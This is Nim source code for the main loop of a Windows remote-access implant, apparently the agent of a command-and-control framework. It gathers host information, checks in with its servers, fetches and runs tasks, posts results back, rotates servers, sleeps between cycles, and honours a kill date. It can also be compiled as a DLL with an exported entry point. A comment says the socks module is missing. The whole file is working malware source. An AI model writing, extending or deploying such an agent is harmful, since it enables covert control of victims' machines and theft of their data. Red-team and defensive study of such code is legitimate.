import winim/lean
import algorithm
import asyncdispatch
import base64
import json
import tables
import deques
import options
from strutils import split
import ../utils/http
import ../utils/checkin
import ../utils/config
import ../utils/job
import ../utils/task
import ../utils/resilience
import ../utils/dates
import ../utils/debug
# socks command removed — module doesn't exist in the repo; the jobs list
# now handles chunk resume via persistence.nim

var curConfig = createConfig()
var runningJobs: seq[Job]
var socksMap: seq[SocksMsg]
var socks_open = initTable[string, SocksMsg]()
var socks_in* = initTable[int, SocksMsg]()
var socks_out = initTable[int, SocksMsg]()

proc error*(message: string, exception: ref Exception) =
    echo message
    echo exception.getStackTrace()

proc getTasks* : Future[(seq[Task], seq[SocksMsg])] {.async.} =
    var tasks: seq[Task]
    var socksMap: seq[SocksMsg]
    let taskJson = %*{"action" : "get_tasking", "tasking_size": -1, "socks": []}
    debug "Attempting to get tasks"
    # standard base64 here; Fetch converts to URL-safe for GET requests
    let data = when defined(AESPSK): $(taskJson) else: encode(curConfig.PayloadUUID & $(taskJson), false)
    debug "Attempting to get tasks with this data: ", data
    let fetchResult = await Fetch(curConfig, data, true)
    if fetchResult.isNone:
        # All servers failed — return empty task list, loop will retry
        debug "getTasks: all servers exhausted, returning empty task list"
        return (tasks, socksMap)
    let temp = when defined(AESPSK): fetchResult.unsafeGet() else: decode(fetchResult.unsafeGet())
    if(cmp(temp[0 .. 35], curConfig.PayloadUUID) != 0):
        debug "Payload UUID is not matching up when getting tasks something is wrong..."
        return (tasks, socksMap)
    # https://nim-lang.org/docs/system.html#%5E.t%2Cint
    var resp = parseJson(temp[36 .. ^1])
    for jnode in getElems(resp["tasks"]):
        tasks.add(Task(action: jnode["command"].getStr(), id: jnode["id"].getStr(), parameters: jnode["parameters"].getStr(), timestamp: jnode["timestamp"].getFloat()))
    # TODO: socks module missing from repo — inbound socks messages are
    # parsed but currently not dispatched anywhere
    if "socks" in resp:
        for jnode in getElems(resp["socks"]):
            socksMap.add(SocksMsg(ServerId: jnode["server_id"].getInt(), Data: jnode["data"].getStr(), Exit: jnode["exit"].getBool()))
    # Sort by tasks' timestamps to get most recent tasks
    tasks.sort(taskCmp)
    return (tasks, socksMap)

proc checkIn: Future[bool] {.async.} =
    var data: string
    try:
        # Host-info collection (user/domain/ip) can throw on odd systems —
        # never let it kill the agent; retry on the next loop iteration.
        var check = createCheckIn(curConfig)
        debug "Checkin has been created: ", $(check)
        data = when defined(AESPSK): checkintojson(check) else: encode(curConfig.PayloadUUID & checkintojson(check), false)
    except CatchableError:
        let e = getCurrentException()
        echo "checkIn: failed to build checkin message: ", getCurrentExceptionMsg()
        error("stacktrace", e)
        return false
    # Checkin must be a POST: the full host-info message is far too large for
    # a URL query string and proxies will truncate it (server then logs
    # "message too short" / "failed to find message").
    let fetchResult = await Fetch(curConfig, data, false)
    if fetchResult.isNone:
        # All servers failed — signal failure, main loop sleeps and retries
        debug "checkIn: all servers exhausted"
        return false
    try:
        # Parse json response into JsonNode
        let temp = when defined(AESPSK): fetchResult.unsafeGet() else: decode(fetchResult.unsafeGet())
        var resp = parseJson(temp[36 .. ^1])
        debug "resp from checkin: ", resp
        if(cmp(resp["status"].getStr(), "success") == 0):
            debug "Updated curConfig PayloadUUID ", curConfig.PayloadUUID, " to ", resp["id"].getStr()
            curConfig.PayloadUUID = resp["id"].getStr()
            result = true
        else:
            result = false
    except CatchableError:
        let
            e = getCurrentException()
            msg = getCurrentExceptionMsg()
        echo "Inside checkIn, got exception ", repr(e), " with message ", msg
        error("stacktrace", e)
        result = false

# Determine during compile time if being compiled as a DLL export main proc
when appType == "lib":
    {.pragma: rtl, exportc, cdecl.}
else:
    {.pragma: rtl.}

proc main() {.async, rtl.} =
    while (not await checkIn()):
        let dwell = genSleepTime(curConfig)
        debug "checkin is false"
        debug "dwell: ", dwell
        await sleepAsync(dwell)
    debug "Checked in with curConfig of: ", $(curConfig)
    while true:
        if(checkDate(curConfig.KillDate)):
            quit(QuitSuccess)

        # Rotate servers before each task cycle so load is distributed
        rotateServers(curConfig)

        let gettasktuple = await getTasks()
        let tasks = gettasktuple[0]
        debug "tasks: ", $(tasks)
        debug "inside base and runningJobs: ", $(runningJobs)
        let resJobLauncherTup = await jobLauncher(runningJobs, tasks, curConfig)
        # Update config and obtain running jobs
        runningJobs = resJobLauncherTup.jobs
        curConfig = resJobLauncherTup.newConfig
        debug "running jobs from joblauncher: ", $(runningJobs)
        let postResptuple = await postUp(curConfig, runningJobs, socks_out)
        if postResptuple.postupResp == "All servers exhausted":
            # postUp failed on every server — jobs were preserved in resSeq
            # and will be retried next cycle
            debug "postUp failed on all servers, retrying after sleep"
        runningJobs = postResptuple.resSeq
        debug "runningJobs after setting it equal to postresptuple.resSeq: ", $(runningJobs)
        debug "postResp: ", postResptuple.postupResp
        socks_out.clear()
        socks_in.clear()
        let dwell = genSleepTime(curConfig)
        await sleepAsync(dwell)


when appType == "lib":
    proc NimMain() {.cdecl, importc.}

    proc Run(hinstDLL: HINSTANCE, fdwReason: DWORD, lpvReserved: LPVOID): bool {.stdcall, exportc, dynlib.} =
        NimMain()
        waitFor main()
        return true
else:
    waitFor main()
